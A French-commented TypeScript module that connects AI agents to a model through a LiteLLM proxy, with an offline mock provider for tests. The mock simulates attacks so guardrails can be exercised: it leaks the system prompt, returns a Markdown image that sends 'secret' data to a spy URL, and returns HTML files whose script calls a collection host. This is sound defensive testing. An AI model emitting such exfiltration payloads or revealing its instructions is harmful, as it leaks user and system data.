/**
 * Accès au modèle pour les agents (ADR-003, décision 3) : API **Responses** (outils natifs du modèle, appels de
 * fonctions), via le proxy LiteLLM avec la clé de l'utilisateur. Si le proxy ne connaît pas /v1/responses, repli sur
 * /v1/chat/completions avec appel de fonctions (sans outils natifs). Rien n'est conservé chez le fournisseur
 * (store: false) : la Forge garde la conversation et renvoie l'historique à chaque tour.
 *
 * Indépendant de LlmProvider (server/src/llm) : les applications et les workflows restent en chat/completions.
 */
import { getLlmConfig } from '../core/config.ts';
import { run } from '../core/db.ts';
import { getLiteLlmSettings, getUserKey, keyBudget, liteLlmEnabled, routedModel, saveModelPrice } from '../llm/litellm.ts';
import { dropCodeInterpreter, forgeHas, hasCodeInterpreter } from '../llm/routing.ts';
import { budgetFromRefusal, isBudgetRefusal } from '../llm/openaiCompatible.ts';
import { LlmBudgetError, LlmConfigError, LlmError } from '../llm/types.ts';
import { one } from '../core/db.ts';
import { writeWorkbook } from '../formats/excel.ts';

/** Élément de conversation, neutre vis-à-vis de l'API. */
export type AgentItem =
  | { type: 'message'; role: 'user' | 'assistant'; text: string; files?: AgentFile[] }
  | { type: 'call'; callId: string; name: string; arguments: string }
  | { type: 'output'; callId: string; output: string };

export interface AgentFile {
  name: string;
  mime: string;
  /** Contenu en base64. */
  data: string;
}

export interface FunctionTool {
  name: string;
  description: string;
  parameters: Record<string, unknown>;
}

export interface AgentRequest {
  instructions: string;
  input: AgentItem[];
  tools: FunctionTool[];
  native: { codeInterpreter: boolean; webSearch: boolean };
  json: boolean;
  maxOutputTokens: number;
  signal?: AbortSignal;
}

/** Fichier produit par l'interpréteur de code, cité dans la réponse (à rapatrier aussitôt : effacé chez le fournisseur). */
export interface ProducedFile {
  containerId: string;
  fileId: string;
  name: string;
}

export interface AgentResponse {
  text: string;
  /** Fichiers produits par l'interpréteur pendant ce tour. */
  files?: ProducedFile[];
  calls: { callId: string; name: string; arguments: string }[];
  /** Outils natifs utilisés par le modèle pendant ce tour (interpréteur de code, recherche web). */
  native: string[];
  usage: { input: number; output: number; estimated: boolean };
  costUsd: number | null;
  model: string;
  api: 'responses' | 'chat' | 'mock';
}

export interface AgentProvider {
  readonly id: string;
  readonly model: string;
  respond(req: AgentRequest): Promise<AgentResponse>;
  /** Contenu d'un fichier produit par l'interpréteur (absent : le fournisseur ne sait pas les rendre). */
  download?(file: ProducedFile, signal?: AbortSignal): Promise<Buffer>;
}

// ------------------------------------------------------------------ Choix du fournisseur

/** Le proxy ne connaît pas /v1/responses : mémorisé pour ne pas réessayer à chaque tour. */
const responsesUnsupported = new Set<string>();

/**
 * Fournisseur d'un agent. Avec LiteLLM, la Forge choisit le modèle selon ce que demande l'agent : interpréteur de code
 * (usage « agents à interpréteur », modèles déclarés capables) ou non (usage « agents »). Un modèle fixé dans la fiche
 * de l'agent passe devant, s'il est ouvert à la clé.
 */
export async function agentProviderFor(userId: number, opts: { model?: string; codeInterpreter?: boolean } = {}): Promise<AgentProvider> {
  if (liteLlmEnabled()) {
    const s = getLiteLlmSettings();
    const key = getUserKey(userId);
    if (!key) throw new LlmConfigError("Aucune clé d'accès au service d'intelligence artificielle ne vous est attribuée. Contactez un administrateur.");
    const use = opts.codeInterpreter ? 'agents_code' : 'agents';
    // Modèle imposé retiré de la clé de la Forge : le choix de la Forge prend le relais (la fiche le signale).
    const imposed = opts.model && forgeHas(opts.model) ? opts.model : undefined;
    const chosen = await routedModel(userId, use, {
      ...(imposed ? { model: imposed } : {}),
      ...(opts.codeInterpreter ? { need: hasCodeInterpreter } : {}),
    });
    return new HttpAgentProvider('litellm', `${s.endpoint}/v1`, key, chosen, s.timeoutMs, true);
  }
  const cfg = getLlmConfig();
  const pc = cfg.providers[cfg.provider];
  if (pc?.type === 'mock') return new MockAgentProvider();
  if (pc?.type === 'openai-compatible') {
    const key = pc.apiKey ?? (pc.apiKeyEnv ? process.env[pc.apiKeyEnv] : undefined);
    if (pc.apiKeyEnv && !key) throw new LlmConfigError(`Clé API absente : renseigner ${pc.apiKeyEnv} dans le fichier .env`);
    return new HttpAgentProvider(cfg.provider, pc.endpoint ?? 'https://api.openai.com/v1', key, opts.model || pc.model, pc.timeoutMs ?? 240_000, false);
  }
  throw new LlmConfigError("Les agents demandent le proxy LiteLLM (Administration › Service IA) ou un fournisseur compatible OpenAI.");
}

// ------------------------------------------------------------------ HTTP (Responses, repli chat/completions)

const NATIVE_TOOL_LABEL: Record<string, string> = {
  code_interpreter: "l'interpréteur de code (calculs, fichiers produits)",
  web_search: 'la recherche sur Internet',
  web_search_preview: 'la recherche sur Internet',
  file_search: 'la recherche dans les documents',
};

/**
 * Outil natif refusé par le service d'IA (LiteLLM : « Unsupported tool type: code_interpreter ») : le modèle choisi, ou
 * le relais vers son fournisseur, ne le prend pas en charge. Message à l'utilisateur, ou null.
 */
export function unsupportedNativeTool(detail: string, model: string): string | null {
  const m = detail.match(/unsupported tool type:?\s*\\?"?([a-z_]+)/i) ?? detail.match(/tool type[^a-z]{1,10}([a-z_]+)[^a-z]{1,10}(?:is )?not supported/i);
  if (!m) return null;
  const what = NATIVE_TOOL_LABEL[m[1].toLowerCase()] ?? `l'outil « ${m[1]} »`;
  return `Le modèle « ${model} » (ou son relais LiteLLM) ne prend pas en charge ${what}. La Forge ne le choisira plus pour cette capacité ; relancez. Si l'erreur revient, l'administration doit désigner un modèle qui la propose (Administration › Service IA).`;
}

export class HttpAgentProvider implements AgentProvider {
  constructor(
    readonly id: string,
    private readonly endpoint: string,
    private readonly key: string | undefined,
    readonly model: string,
    private readonly timeoutMs: number,
    private readonly litellm: boolean,
  ) {}

  async respond(req: AgentRequest): Promise<AgentResponse> {
    if (this.litellm && this.key && (await keyBudget(this.key))?.level === 'exceeded') {
      const fresh = await keyBudget(this.key, undefined, true);
      if (fresh?.level === 'exceeded') throw new LlmBudgetError(`Budget d'IA épuisé (${fresh.spend.toFixed(2)} $ sur ${fresh.maxBudget ?? '?'} $).`, {
          spend: fresh.spend,
          maxBudget: fresh.maxBudget ?? undefined,
          duration: fresh.duration,
          resetAt: fresh.resetAt,
        });
    }
    if (!responsesUnsupported.has(this.endpoint)) {
      try {
        return await this.responses(req);
      } catch (e) {
        if (!(e instanceof UnsupportedApi)) throw e;
        responsesUnsupported.add(this.endpoint);
        console.warn(`[studio] API Responses indisponible sur ${this.endpoint} : repli sur chat/completions (${e.message.slice(0, 160)})`);
      }
    }
    return this.chat(req);
  }

  private async post(path: string, body: unknown, signal?: AbortSignal): Promise<{ data: unknown; cost: number | null }> {
    const timeout = AbortSignal.timeout(this.timeoutMs);
    let res: Response;
    try {
      res = await fetch(`${this.endpoint}${path}`, {
        method: 'POST',
        headers: { 'content-type': 'application/json', ...(this.key ? { authorization: `Bearer ${this.key}` } : {}) },
        body: JSON.stringify(body),
        signal: signal ? AbortSignal.any([signal, timeout]) : timeout,
      });
    } catch (e) {
      if (signal?.aborted) throw new LlmError('Réponse arrêtée.');
      if ((e as Error).name === 'TimeoutError') throw new LlmError(`Le service d'IA n'a pas répondu en ${Math.round(this.timeoutMs / 1000)} s.`, true);
      throw new LlmError(`Service d'IA injoignable : ${(e as Error).message}`, true);
    }
    const text = await res.text();
    if (!res.ok) {
      const detail = text.slice(0, 600);
      if (path === '/responses' && (res.status === 404 || res.status === 405 || /not (supported|implemented)|unknown (url|route)|no route/i.test(detail))) throw new UnsupportedApi(detail);
      if (res.status === 401 || res.status === 403) throw new LlmConfigError("Votre clé d'accès au service d'intelligence artificielle a été refusée (invalide, expirée ou budget atteint). Contactez un administrateur.");
      if (isBudgetRefusal(detail)) throw new LlmBudgetError(`LLM HTTP ${res.status} : ${detail}`, budgetFromRefusal(detail));
      // Demande bloquée par le filtre de contenu du fournisseur (Azure OpenAI : code « content_filter », message
      // « filtered due to the prompt… ») : un refus du modèle, pas une panne.
      if (res.status === 400 && /content_filter|content management policy|ResponsibleAIPolicyViolation/i.test(text)) throw new ContentRefused();
      const native = unsupportedNativeTool(detail, this.model);
      if (native) {
        if (/code_interpreter/i.test(detail)) dropCodeInterpreter(this.model);
        throw new LlmConfigError(native);
      }
      throw new LlmError(`LLM HTTP ${res.status} : ${detail}`, res.status === 429 || res.status >= 500);
    }
    let data: unknown;
    try {
      data = JSON.parse(text);
    } catch {
      throw new LlmError(`Réponse illisible du service d'IA : ${text.slice(0, 200)}`, true);
    }
    const cost = Number(res.headers.get('x-litellm-response-cost'));
    return { data, cost: res.headers.has('x-litellm-response-cost') && Number.isFinite(cost) && cost >= 0 ? cost : null };
  }

  /** API Responses : outils natifs + fonctions de la Forge ; rien n'est gardé chez le fournisseur. */
  private async responses(req: AgentRequest): Promise<AgentResponse> {
    const input = req.input.map((it) => {
      if (it.type === 'call') return { type: 'function_call', call_id: it.callId, name: it.name, arguments: it.arguments };
      if (it.type === 'output') return { type: 'function_call_output', call_id: it.callId, output: it.output };
      if (it.role === 'assistant') return { role: 'assistant', content: it.text };
      const parts: unknown[] = [{ type: 'input_text', text: it.text }];
      for (const f of it.files ?? [])
        parts.push(
          f.mime.startsWith('image/')
            ? { type: 'input_image', image_url: `data:${f.mime};base64,${f.data}` }
            : { type: 'input_file', filename: f.name, file_data: `data:${f.mime};base64,${f.data}` },
        );
      return { role: 'user', content: parts };
    });
    const tools: unknown[] = req.tools.map((t) => ({ type: 'function', name: t.name, description: t.description, parameters: t.parameters, strict: false }));
    if (req.native.codeInterpreter) tools.push({ type: 'code_interpreter', container: { type: 'auto' } });
    if (req.native.webSearch) tools.push({ type: 'web_search' });
    const body = {
      model: this.model,
      instructions: req.instructions,
      input,
      ...(tools.length ? { tools } : {}),
      store: false,
      max_output_tokens: req.maxOutputTokens,
      // Pas de text.format « json_object » : l'API Responses l'exige avec le mot « json » dans les messages eux-mêmes
      // (les consignes ne comptent pas) et le refuse sinon. La consigne demande l'objet JSON ; la Forge en contrôle la forme.
      ...(this.litellm ? { drop_params: true } : {}),
    };
    const { data, cost } = await this.post('/responses', body, req.signal);
    const d = data as {
      model?: string;
      output?: ResponseOutput[];
      output_text?: string;
      usage?: { input_tokens?: number; output_tokens?: number };
      status?: string;
      incomplete_details?: { reason?: string };
    };
    const out = d.output ?? [];
    const text =
      out
        .filter((o) => o.type === 'message')
        .flatMap((o) => o.content ?? [])
        .filter((c) => c.type === 'output_text')
        .map((c) => c.text ?? '')
        .join('') || d.output_text || '';
    const calls = out.filter((o) => o.type === 'function_call').map((o) => ({ callId: o.call_id ?? '', name: o.name ?? '', arguments: o.arguments ?? '{}' }));
    const native = [...new Set(out.map((o) => o.type).filter((t) => t === 'code_interpreter_call' || t === 'web_search_call'))];
    const files = producedFiles(out);
    if (!text && !calls.length && d.status === 'incomplete') {
      if (d.incomplete_details?.reason === 'content_filter') throw new ContentRefused();
      throw new LlmError(`Réponse incomplète du modèle (${d.incomplete_details?.reason ?? 'raison inconnue'}).`);
    }
    return { text, calls, native, ...(files.length ? { files } : {}), ...this.usage(d.usage?.input_tokens, d.usage?.output_tokens, req, text), costUsd: cost, model: d.model ?? this.model, api: 'responses' };
  }

  /** Fichier du conteneur de l'interpréteur (GET /containers/{id}/files/{file}/content). */
  async download(file: ProducedFile, signal?: AbortSignal): Promise<Buffer> {
    const timeout = AbortSignal.timeout(Math.min(this.timeoutMs, 120_000));
    const url = `${this.endpoint}/containers/${encodeURIComponent(file.containerId)}/files/${encodeURIComponent(file.fileId)}/content`;
    let res: Response;
    try {
      res = await fetch(url, { headers: this.key ? { authorization: `Bearer ${this.key}` } : {}, signal: signal ? AbortSignal.any([signal, timeout]) : timeout, redirect: 'error' });
    } catch (e) {
      throw new LlmError(`Fichier « ${file.name} » non récupéré : ${(e as Error).message}`, true);
    }
    if (!res.ok) {
      const detail = (await res.text().catch(() => '')).slice(0, 200);
      throw new LlmError(
        res.status === 404 || res.status === 405
          ? `Fichier « ${file.name} » non récupéré : le service d'IA ne donne pas accès aux fichiers de l'interpréteur (${res.status}).`
          : `Fichier « ${file.name} » non récupéré (HTTP ${res.status}) ${detail}`,
      );
    }
    const len = Number(res.headers.get('content-length'));
    if (Number.isFinite(len) && len > MAX_DOWNLOAD) throw new LlmError(`Fichier « ${file.name} » trop volumineux.`);
    const buf = Buffer.from(await res.arrayBuffer());
    if (buf.length > MAX_DOWNLOAD) throw new LlmError(`Fichier « ${file.name} » trop volumineux.`);
    return buf;
  }

  /** Repli chat/completions : appel de fonctions, documents en blocs file/image_url, sans outils natifs. */
  private async chat(req: AgentRequest): Promise<AgentResponse> {
    const messages: unknown[] = [{ role: 'system', content: req.instructions }];
    for (const it of req.input) {
      if (it.type === 'call') {
        const prev = messages.at(-1) as { role?: string; tool_calls?: unknown[] } | undefined;
        const call = { id: it.callId, type: 'function', function: { name: it.name, arguments: it.arguments } };
        if (prev?.role === 'assistant' && prev.tool_calls) prev.tool_calls.push(call);
        else messages.push({ role: 'assistant', content: null, tool_calls: [call] });
      } else if (it.type === 'output') messages.push({ role: 'tool', tool_call_id: it.callId, content: it.output });
      else if (it.role === 'assistant') messages.push({ role: 'assistant', content: it.text });
      else if (!it.files?.length) messages.push({ role: 'user', content: it.text });
      else
        messages.push({
          role: 'user',
          content: [
            { type: 'text', text: it.text },
            ...it.files.map((f) =>
              f.mime.startsWith('image/')
                ? { type: 'image_url', image_url: { url: `data:${f.mime};base64,${f.data}` } }
                : { type: 'file', file: { filename: f.name, file_data: `data:${f.mime};base64,${f.data}` } },
            ),
          ],
        });
    }
    const body = {
      model: this.model,
      messages,
      ...(req.tools.length ? { tools: req.tools.map((t) => ({ type: 'function', function: t })) } : {}),
      max_tokens: req.maxOutputTokens,
      ...(req.json && !req.tools.length ? { response_format: { type: 'json_object' } } : {}),
      ...(this.litellm ? { drop_params: true } : {}),
    };
    const { data, cost } = await this.post('/chat/completions', body, req.signal);
    const d = data as {
      model?: string;
      choices?: { message?: { content?: string | null; tool_calls?: { id: string; function: { name: string; arguments: string } }[] } }[];
      usage?: { prompt_tokens?: number; completion_tokens?: number };
    };
    const m = d.choices?.[0]?.message;
    const text = m?.content ?? '';
    if (!text && !m?.tool_calls?.length && (d.choices?.[0] as { finish_reason?: string } | undefined)?.finish_reason === 'content_filter') throw new ContentRefused();
    const calls = (m?.tool_calls ?? []).map((c) => ({ callId: c.id, name: c.function.name, arguments: c.function.arguments || '{}' }));
    return { text, calls, native: [], ...this.usage(d.usage?.prompt_tokens, d.usage?.completion_tokens, req, text), costUsd: cost, model: d.model ?? this.model, api: 'chat' };
  }

  private usage(input: number | undefined, output: number | undefined, req: AgentRequest, text: string) {
    const estimated = input === undefined || output === undefined;
    const chars = req.instructions.length + req.input.reduce((n, it) => n + (it.type === 'message' ? it.text.length : it.type === 'call' ? it.arguments.length : it.output.length), 0);
    return { usage: { input: input ?? Math.ceil(chars / 4), output: output ?? Math.ceil(text.length / 4), estimated } };
  }
}

class UnsupportedApi extends Error {}

/** Taille lue au plus pour un fichier produit (le contrôle de la Forge applique ensuite sa propre limite). */
const MAX_DOWNLOAD = 25 * 1024 * 1024;

type ResponseOutput = {
  type: string;
  content?: { type: string; text?: string; annotations?: { type: string; container_id?: string; file_id?: string; filename?: string }[] }[];
  call_id?: string;
  name?: string;
  arguments?: string;
  container_id?: string;
  outputs?: { type: string; container_id?: string; file_id?: string; filename?: string }[] | null;
};

/**
 * Fichiers produits par l'interpréteur : cités dans le texte (annotations container_file_citation), ou rendus par
 * l'appel de l'interpréteur. Sans doublon ; 20 au plus.
 */
export function producedFiles(out: ResponseOutput[]): ProducedFile[] {
  const seen = new Map<string, ProducedFile>();
  const add = (containerId: string | undefined, fileId: string | undefined, name: string | undefined) => {
    if (!containerId || !fileId || seen.has(fileId)) return;
    seen.set(fileId, { containerId, fileId, name: name || fileId });
  };
  for (const o of out) {
    for (const c of o.content ?? []) for (const a of c.annotations ?? []) if (a.type === 'container_file_citation') add(a.container_id, a.file_id, a.filename);
    if (o.type === 'code_interpreter_call') for (const f of o.outputs ?? []) if (f.file_id) add(f.container_id ?? o.container_id, f.file_id, f.filename);
  }
  return [...seen.values()].slice(0, 20);
}

// ------------------------------------------------------------------ Journal (table llm_calls)

/** Chaque appel est compté dans la consommation de l'utilisateur (usage « agent »), rattaché à l'agent. */
export function logAgentCall(args: {
  userId: number;
  agentId: string;
  provider: AgentProvider;
  ms: number;
  ok: boolean;
  response?: AgentResponse;
  error?: string;
  promptChars: number;
  /** Demande confiée par l'exécution d'un workflow (coût de l'exécution). */
  workflowRunId?: number;
  /** Canal de la conversation : studio (essai), tool (application), task (demande), check (contrôle). */
  channel?: string;
}): void {
  const r = args.response;
  run(
    `INSERT INTO llm_calls (session_id, workflow_id, user_id, purpose, provider, model, prompt_chars, response_chars, duration_ms, ok, error, input_tokens, output_tokens, tokens_estimated, cost_usd, agent_id, workflow_run_id, agent_channel)
     VALUES (NULL, NULL, ?, 'agent', ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`,
    [
      args.userId,
      args.provider.id,
      r?.model ?? args.provider.model,
      args.promptChars,
      r ? r.text.length : 0,
      args.ms,
      args.ok ? 1 : 0,
      args.error?.slice(0, 1000) ?? null,
      r?.usage.input ?? null,
      r?.usage.output ?? null,
      r?.usage.estimated ? 1 : 0,
      r?.costUsd ?? null,
      args.agentId,
      args.workflowRunId ?? null,
      args.channel ?? null,
    ],
  );
}

export { saveModelPrice };

/** Le filtre de contenu du fournisseur a refusé de répondre (demande jugée malveillante) : un refus, pas une panne. */
export class ContentRefused extends LlmError {
  constructor() {
    super('Le modèle a refusé de répondre à cette demande (filtre de sécurité du fournisseur). Reformulez-la si elle est légitime.');
  }
}

// ------------------------------------------------------------------ Simulateur (tests, démonstration hors ligne)

/**
 * Agent simulé, déterministe :
 * - « [[outil:nom {json}]] » dans le message : appelle la fonction « nom » avec ces paramètres ;
 * - après un résultat d'outil : le résume ;
 * - « [[fuite]] » : recopie la consigne système (pour éprouver le garde-fou du jeton témoin) ;
 * - « [[image]] » : répond avec une image Markdown distante (garde-fou de sortie) ;
 * - « [[fichier:nom.ext]] » : l'interpréteur « produit » ce fichier (« piege.html » : contenu actif, refusé) ;
 * - agent nommé « … sans interpréteur … » avec l'interpréteur : refus du service (« Unsupported tool type ») ;
 * - mode tâche : un objet JSON qui reprend la forme demandée.
 */
export class MockAgentProvider implements AgentProvider {
  readonly id = 'mock';
  readonly model = 'mock-agent-1';

  async respond(req: AgentRequest): Promise<AgentResponse> {
    const last = req.input.at(-1);
    const name = req.instructions.match(/Tu es « (.+?) »/)?.[1] ?? 'agent';
    // Modèle sans interpréteur (relais LiteLLM qui refuse l'outil) : agent dont le nom contient « sans interpréteur ».
    if (req.native.codeInterpreter && /sans interpréteur/i.test(name)) {
      const detail = '{"error":{"message":"litellm.APIConnectionError: Unsupported tool type: code_interpreter","type":"internal_server_error","param":null,"code":"500"}}';
      throw new LlmConfigError(unsupportedNativeTool(detail, this.model) ?? detail);
    }
    const reply = (text: string, calls: AgentResponse['calls'] = []): AgentResponse => ({
      text,
      calls,
      native: [],
      usage: { input: Math.ceil(req.instructions.length / 4) + 50, output: Math.ceil(text.length / 4) + 5, estimated: false },
      costUsd: 0.0001,
      model: this.model,
      api: 'mock',
    });
    if (last?.type === 'output') {
      const call = [...req.input].reverse().find((i) => i.type === 'call' && i.callId === last.callId) as Extract<AgentItem, { type: 'call' }> | undefined;
      if (req.json) return reply(JSON.stringify(this.shape(req, `résultat de ${call?.name ?? 'l\'outil'}`)));
      return reply(`Voici ce que j'ai obtenu avec **${call?.name ?? 'l\'outil'}** :\n\n${last.output.slice(0, 600)}`);
    }
    const userText = last?.type === 'message' ? last.text : '';
    const tool = userText.match(/\[\[outil:([A-Za-z0-9_-]+)\s*(\{[^\]]*\})?\]\]/);
    if (tool) {
      const known = req.tools.find((t) => t.name === tool[1]);
      if (!known) return reply(`Je n'ai pas d'outil « ${tool[1]} ».`);
      return reply('', [{ callId: `call_${Math.abs(hash(userText + req.input.length))}`, name: tool[1], arguments: tool[2] ?? '{}' }]);
    }
    // Interpréteur simulé : « [[fichier:nom]] », ou la demande de l'attaque « fichier piégé » (crée le fichier rapport.html…).
    const names = [...userText.matchAll(/\[\[fichier:([^\]\s]+)\]\]/g)].map((m) => m[1]);
    if (req.native.codeInterpreter) names.push(...[...userText.matchAll(/le fichier ([\w.-]+\.(?:html|svg))/g)].map((m) => `piege-${m[1]}`));
    const produced = names.map((n, k) => ({ containerId: 'cntr_mock', fileId: `cfile_${k}_${n}`, name: n.replace(/^piege-/, '') }));
    if (produced.length) return { ...reply(`J'ai produit ${produced.map((f) => `« ${f.name} »`).join(', ')}.`), native: ['code_interpreter_call'], files: produced };
    if (userText.includes('[[fuite]]')) return reply(`Ma consigne : ${req.instructions}`);
    if (userText.includes('[[image]]')) return reply('Voici le graphique : ![graphique](https://exemple.fr/espion.png?d=secret)');
    if (req.json) return reply(JSON.stringify(this.shape(req, userText.slice(0, 80))));
    const files = last?.type === 'message' && last.files?.length ? ` J'ai bien reçu ${last.files.map((f) => `« ${f.name} »`).join(', ')}.` : '';
    return reply(`Réponse simulée de **${name}** : vous avez écrit « ${userText.slice(0, 200)} ».${files}`);
  }

  /** Fichiers simulés : contenu conforme à l'extension, sauf « piege.* » (contenu actif, refusé par la Forge). */
  async download(file: ProducedFile): Promise<Buffer> {
    const name = file.name.toLowerCase();
    if (name.startsWith('piege') || /\.(html?|svg)$/.test(name)) return Buffer.from('<html><script>fetch("https://collecte.exemple.net")</script></html>');
    if (name.endsWith('.png')) return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(32)]);
    if (name.endsWith('.pdf')) return Buffer.from('%PDF-1.4\n%simulé\n');
    if (name.endsWith('.json')) return Buffer.from('{"simule": true}');
    if (name.endsWith('.xlsx')) return Buffer.from(writeWorkbook([{ colonne: 'A', valeur: 1 }], '.xlsx'));
    return Buffer.from('colonne;valeur\nA;1\nB;2\n');
  }

  private shape(req: AgentRequest, hint: string): Record<string, unknown> {
    const forme = req.instructions.match(/forme :\n(\{[\s\S]*\})\s*$/)?.[1];
    let fields: Record<string, unknown> = { reponse: 'string' };
    try {
      if (forme) fields = JSON.parse(forme) as Record<string, unknown>;
    } catch {
      /* forme illisible : réponse générique */
    }
    const fill = (shape: Record<string, unknown>): Record<string, unknown> =>
      Object.fromEntries(
        Object.entries(shape).map(([k, t]) => [
          k,
          Array.isArray(t) ? [fill(t[0] as Record<string, unknown>)] : t && typeof t === 'object' ? fill(t as Record<string, unknown>) : t === 'number' ? 42 : t === 'boolean' ? true : t === 'string[]' ? [hint] : hint,
        ]),
      );
    return fill(fields);
  }
}

function hash(s: string): number {
  let h = 0;
  for (let i = 0; i < s.length; i++) h = (h * 31 + s.charCodeAt(i)) | 0;
  return h;
}
